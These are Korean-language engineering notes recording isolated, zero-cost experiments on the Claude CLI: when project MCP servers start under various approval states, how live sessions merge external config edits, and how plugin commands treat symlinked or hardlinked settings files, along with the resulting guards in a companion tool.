  모델 호출이 필요 없다 — 서버 기동은 인증 전에 일어난다(무료로 반복 가능). `HOME`까지 바꾼 격리 홈은
  로그인되지 않은 상태였다(`auth status` → `loggedIn: false`).

### 실행 시점 확인 — 승인 대기(Pending)는 "안 뜬다"가 아니다 (2026-10-13, 과금 0)

- **관측 방법**: `env -i HOME=$T/home`으로 격리 홈을 만들고 로그아웃을 확인한다(`auth status` → `loggedIn: false`,
  로그인 상태면 중단하는 가드). git으로 초기화한 합성 프로젝트의 `.mcp.json`에 합성 stdio 서버를 둔다. 실행되면
  마커 파일을 만든다. 매 행에 user 스코프 대조군 서버를 함께 두었고, 대조군은 모든 행에서 떴다.
  `claude mcp get` 뒤에 마커를 지우고 `claude -p`(헤드리스) 실행으로 서버 기동 여부만 마커로 판정했다.
  CLI 2.1.296, `total_cost_usd` 0, 행당 1–5초. 실험 뒤 임시 디렉터리를 삭제했다.

| 설정 | `mcp get` 표시 | `get`이 띄움 | `-p`에서 뜸 |
|---|---|---|---|
| 미승인 | Pending | 아니요 | **예** |
| 미승인 + `disabledMcpServers` | Pending | 아니요 | 아니요 |
| 승인(trust true, local `enabledMcpjsonServers`) | 연결 시도(Failed to connect — 합성 서버가 즉시 종료) | 예 | 예 |
| 승인 + `disabledMcpServers` | Disabled for this project | 아니요 | 아니요 |
| trust false + local 승인 | Pending | 아니요 | **예** |
| 같은 저장소에 승인+거부 | Rejected | 아니요 | 아니요 |
| git 루트 local 승인, 하위 디렉터리에서 실행 | 승인 표시 | 예 | 예 |

- **도구 함정**: `claude mcp get`은 승인된 서버를 헬스체크로 **직접 띄운다.** 첫 실행에서 마커를 `get` 전에 지웠더니
  `get`이 남긴 마커를 런타임 기동으로 오판해 모든 행이 "떴다"로 나왔다. 마커는 `get` **뒤에** 지운다.
- **파급**:
  - ① Pending은 표시 상태일 뿐이다. 헤드리스 실행에서는 뜬다 — "승인 전이라 안 뜬다"고 쓰면 틀린다.
  - ② `disabledMcpServers`는 승인 상태와 무관하게 기동을 막는다. 그래서 `ctk mcp disable`은 `.mcp.json` 서버에도
    실제로 효과가 있다(표시는 Pending으로 남을 수 있다).
  - ③ 켜기(`enable`)에서 기동을 막는 것은 확인된 범위에서 **거부(Rejected)**뿐이다.
  - ④ 하위 디렉터리에서 실행해도 git 루트의 local 설정이 표시에 적용됐다.
- **미측정**: 대화형 세션(Pending 서버에 승인 프롬프트를 띄우는지·띄우기 전 기동 여부) · trust의 상위 디렉터리 상속 ·
  거부만 있는 경우·저장소 간 교차 조합 · `enableAllProjectMcpServers`.

### 실행 중 세션은 외부 변경을 덮어쓰지 않는다 — L3 (2026-10-13, 과금 0)

- **관측 방법**: `CLAUDE_CONFIG_DIR=$T/cfg`(실제 `~/.claude.json` 불사용)로 tmux 안에서 **대화형** 세션을 띄웠다. 프롬프트는 보내지 않고 슬래시 명령(`/mcp`·`/exit`)만 썼다(세션 기록 확인, `lastCost` 0·토큰 0). user 스코프 합성 stdio 서버 `srv-a`(실행되면 마커), local 스코프 `keymaker`(프로젝트 키 생성용). 세션이 떠 있는 동안 빌드된 `ctk mcp disable|enable`로 같은 파일을 바꿨다. CLI 2.1.296.

| 경로 | 세션이 본 상태 | ctk가 쓴 뒤 파일 | 세션 동작 뒤 파일 |
|---|---|---|---|
| 종료(`/exit`) — 같은 프로젝트 항목에 키 19개(`last*` 통계·`lastSessionId` 등)와 최상위 `tips*`를 씀 | `srv-a` 켜짐 | `["srv-a"]` | `["srv-a"]` (보존) |
| 세션 `/mcp`로 `keymaker` 끄기 — 세션 화면은 `srv-a` 꺼짐(낡음) | `["srv-a"]` | `[]` (ctk enable) | `["keymaker"]` (낡은 `srv-a` 되살리지 않음) |
| 세션 `/mcp`로 `keymaker` 켜기 — 세션 화면은 `srv-a` 켜짐(낡음) | `["keymaker"]` | `["keymaker","srv-a"]` (ctk disable) | `["srv-a"]` (ctk 변경 보존) |

- 30초 유휴 동안 세션은 파일을 쓰지 않았다.
- **파급**:
  - ① 하네스는 `.claude.json`을 **현재 파일을 다시 읽어 합쳐 쓴다**(메모리 사본으로 통째 덮어쓰지 않는다) — 관측한 세 경로에서 lost update는 없었다.
  - ② 단 세션의 **화면은 낡은 채로 남는다**(`/mcp`가 외부 변경을 반영하지 않았다). 이미 뜬 서버가 그 자리에서 내려가는지는 재지 않았다 — 그래서 재시작 안내(결정 D1)는 여전히 필요하다. 근거가 "덮어쓸 수 있어서"에서 "실행 중 세션은 변경을 모른다"로 바뀐다.
  - ③ 이 실측은 파일 쓰기 축이다. 같은 순간에 두 프로세스가 쓰는 경쟁(ctk의 CAS 창)은 재지 않았다.
- **인증 격리 주의(관측)**: 빈 `CLAUDE_CONFIG_DIR`에서도 `auth status`가 `loggedIn: true`(`oauth_token`)였고 세션 배너는 **API Usage Billing**이었다 — 자격 증명은 config dir 밖에서 온다. 그래서 격리 dir 세션에 프롬프트를 보내면 과금된다. 이 자격 증명은 claude.ai 구독이 아니라서 동기화(`synced`) 플러그인이 내려오지 않았다(`plugins/` 아래 `synced` 없음) → synced 미측정은 그대로다.

### `claude plugin`의 심볼릭 링크 설정 쓰기 — 스코프마다 다르다 (2026-10-25, CLI 2.1.310, 과금 0)

- **관측 방법**: 격리 `HOME`·`CLAUDE_CONFIG_DIR`에 합성 마켓플레이스(`spikes/fixtures/.../synth-mp`)를 설치하고, 설정 파일을
  격리 dir 밖 파일로 가는 링크로 바꾼 뒤 `claude --safe-mode plugin disable|enable -s <scope>`(ctk와 같은 프로파일)를 실행했다.
  모델 호출은 없다.

| 링크로 바꾼 파일 | 명령 | 결과 |
|---|---|---|
| user `settings.json` | `disable -s user` | EXIT=0 · 링크 유지 · **대상 파일이 바뀜**(따라 쓴다) |
| `.claude.json` | `enable -s user` | EXIT=0 · 링크 유지 · 대상 파일이 바뀜 |
| project `.claude/settings.json`(대상이 프로젝트 밖) | `enable -s project` | **EXIT=1** `SymlinkWriteRefusedError: Refusing to write through symlink` |
| project `.claude/settings.json`(대상이 같은 디렉터리, 상대 링크) | `enable -s project` | **EXIT=1** 같은 거부 |
| project `.claude/settings.local.json` | `enable -s local` | **EXIT=1** 같은 거부 |
| project **`.claude` 디렉터리 자체**(설정 파일은 일반 파일) | `enable -s project` | **EXIT=1** `Refusing to write into symlinked directory` |

- **파급**:
  - ① 위 「CLI의 쓰기 방식」의 번들 판독("링크 경유 쓰기를 거부")은 **project·local 설정에만** 맞다. user 설정과 `.claude.json`은
    링크를 따라 쓴다.
  - ② 이 가드가 없을 때 `move`의 실패 경로: user→project 이동에서 project 설정이 링크면 user disable은 성공하고 project enable은
    거부된다. 그다음 자체 롤백의 사전 패스가 링크를 보고 `restore_target_symlink`로 멈춘다. 결과는 **어디서도 켜지지 않은 반쯤 적용된 이동**이다.
    user 설정이 링크면 이동은 성공하지만 나중의 `ctk rollback`이 거부된다.
  - ③ 그래서 `move`는 백업 전에 from/to settings에 복원기와 **같은 판정**(`isSymlink`, 말단 lstat)을 돌려 `settings_symlink`로
    거부한다(쓰기 0). `.claude.json`은 복원 대상이 아니라서 링크여도 막지 않는다.
  - ⑤ **하드링크(같은 날 실측)**: `disable -s user`는 user `settings.json`을, `enable -s user`는 `.claude.json`(`pluginUsage`)을
    임시 파일 → rename으로 써서 **링크를 끊는다**(nlink 2→1, inode 변경, 다른 사본은 옛 값). `disable`은 `.claude.json`을 쓰지 않았다.
    그래서 `move`는 settings와 `.claude.json` 중 하나라도 하드링크면 `config_hardlink`로 거부한다. `ctk mcp`도 같은 이유로 거부한다(`hardlink` guard).
  - ④ 상위 `.claude`가 링크인 경우는 막지 않는다. enable은 실패하지만 말단 파일이 일반 파일이라 자체 롤백이 복원한다(판정이
    이동·복원 양쪽에서 같다). 남는 한계는 검사와 `claude` 실행 사이에 말단이 링크로 바뀌는 경우(TOCTOU, 같은 사용자의 동시 쓰기)다.

### 미측정

- 하네스가 **동기화(`synced`) 플러그인**에 대해 `disabledMcpServers`의 `plugin:<n>:<s>`를 따르는가. (격리 dir의 자격 증명이 구독이 아니라 동기화 플러그인이 내려오지 않았다 — 구독 로그인이 필요하다)
- 두 프로세스가 같은 순간에 `.claude.json`을 쓰는 경쟁(ctk CAS 창과 세션 쓰기의 겹침) — 위 L3는 순차 실측이다.
